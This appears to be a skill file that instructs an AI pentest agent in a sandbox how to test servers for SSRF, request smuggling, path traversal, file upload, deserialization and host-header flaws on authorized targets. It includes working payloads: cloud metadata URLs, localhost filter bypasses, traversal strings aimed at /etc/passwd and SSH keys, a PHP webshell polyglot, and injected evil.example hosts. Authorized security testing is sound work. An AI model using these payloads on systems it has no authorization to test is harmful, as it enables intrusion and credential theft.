---
name: server-side
description: Server-side vulnerability testing — SSRF, HTTP request smuggling, path traversal, file upload, insecure deserialization, host-header injection. Use when probing server-side processing on an authorized target.
---

# Server-Side

Test server-side processing for flaws that reach internal services, read files, or run code on a target you are authorized to test. Covers SSRF, HTTP request smuggling, path traversal, file upload, insecure deserialization, and host-header injection.

## Classes and probes

- **SSRF.** Any parameter the server fetches — url, image, webhook, RSS, profile picture. Point it at a listener you run in the sandbox (see Tooling) and watch for the callback. Then reach internal services: `http://169.254.169.254/latest/meta-data/` (AWS), `http://metadata.google.internal/computeMetadata/v1/` with header `Metadata-Flavor: Google` (GCP), `http://127.0.0.1:<port>/`. Bypass a string blocklist with alternate forms of localhost: `http://2130706433/`, `http://0x7f000001/`, `http://127.1/`, `http://[::1]/`, `http://0/`. For a raw TCP service behind a curl-based fetch, bridge with `gopher://127.0.0.1:6379/_<url-encoded bytes>`.
- **HTTP request smuggling.** A front-end and back-end that disagree on request length. CL.TE — send both `Content-Length` and `Transfer-Encoding: chunked`; the front-end honours one, the back-end the other, so a prefix smuggles into the next request. TE.CL is the reverse. Probe TE obfuscation the back-end may still parse: `Transfer-Encoding: chunked` with a trailing space, `xchunked`, or a second `Transfer-Encoding: x` line. A timeout after a crafted CL/TE pair, or a 400 on the following request, signals desync.
- **Path traversal.** A filename or path parameter read from disk. Climb out: `../../../etc/passwd`, Windows `..\..\..\windows\win.ini`. Defeat filters with encoding: `..%2f..%2f..%2fetc%2fpasswd`, double `..%252f`, UTF-8 overlong `%c0%ae%c0%ae/`. High-value reads: `/etc/passwd`, `/proc/self/environ`, `~/.ssh/id_rsa`, app config and `.env`.
- **File upload.** Server accepts a file it may later execute or serve. Bypass an extension check with `.php`, `.pht`, `.phtml`, `.phar`, `.jsp`, `.aspx`, or a trailing dot/space. Bypass a content-type check by setting `Content-Type: image/png` on a script body. Bypass a magic-byte check with a polyglot — real header bytes (`FF D8 FF E0` JPEG, `89 50 4E 47` PNG) then the payload, e.g. `exiftool -Comment='<?php system($_GET["c"]); ?>' in.jpg -o shell.php`. Confirm by fetching the uploaded path and running a benign command.
- **Insecure deserialization.** A serialized blob in a cookie, parameter, or body. Fingerprint by prefix: Java `rO0`/`AC ED 00 05`, PHP `Tzo`/`YTo`, Ruby `BAh`/`04 08`, .NET `AAEAAA`, Python pickle `gAN`/`gAR`. Blind sinks wrap the parse in try/catch, so the response is unchanged whether the gadget fired — prove it out-of-band: a gadget that calls back to your sandbox listener, or a timing gadget (`ping -n 9 127.0.0.1` vs a fast control). A null response is not evidence of a block.
- **Host-header injection.** The app builds a URL from the request Host. Send `Host: evil.example`, or keep a valid Host and add `X-Forwarded-Host: evil.example` / `X-Forwarded-Server` / `X-Original-Host`. Watch for the injected host in a password-reset link, a redirect `Location`, a CORS origin, or a cached response. A reflected host in a reset email is poisoning; a reflected host in a cache key omission is cache poisoning.

## Workflow

1. Map the server-side processing points: what the app fetches, parses, reads, uploads, or deserializes.
2. Send one minimal probe per class and read the response for the signal above — a callback, a timing gap, a reflected value, an error.
3. Confirm with a context-matched payload before escalating. A lead is not proof.
4. Escalate deliberately: internal access, a file read, or proven command execution.
5. Save a reproducible PoC — the exact request and response — to the findings file.

## Tooling in Travail

- Run everything from the sandbox shell. It is root with network and lasts until the container stops.
- For an SSRF or blind-deserialization callback, run a listener in the sandbox and point the target at it: `python3 -m http.server 8000`, or `nc -lvnp 9001` for a raw catcher. The target reaches it over the sandbox network; log the source IP and path to confirm which primitive fired.
- Send raw and malformed requests with `curl`; for smuggling that needs exact bytes, use a short `python3` socket script. Reach a local target at `host.docker.internal` or on the local network.
- Install what you need and reuse it: `apt-get install -y curl exiftool netcat-openbsd`.
- Use the browser tools only for a rendered sink, and only on a public address — they refuse localhost and private IPs. For every local target use `curl`.
- There is no Burp. Repeat and mutate requests with `curl` and scripts, not a proxy UI.

## Evidence

Write each finding to a file under the project (`/workspace`): the class, the payload, the request, the response or callback log, the impact, and a fix. Browser screenshots go to the chat, not to a file.

## Rules

- Only test a target the operator is authorized to test.
- Confirm before you escalate; a callback or a reflected value is a lead until you prove impact.
- Prefer a read or a benign marker over a destructive payload. Do not write, delete, or corrupt target data to prove a point.
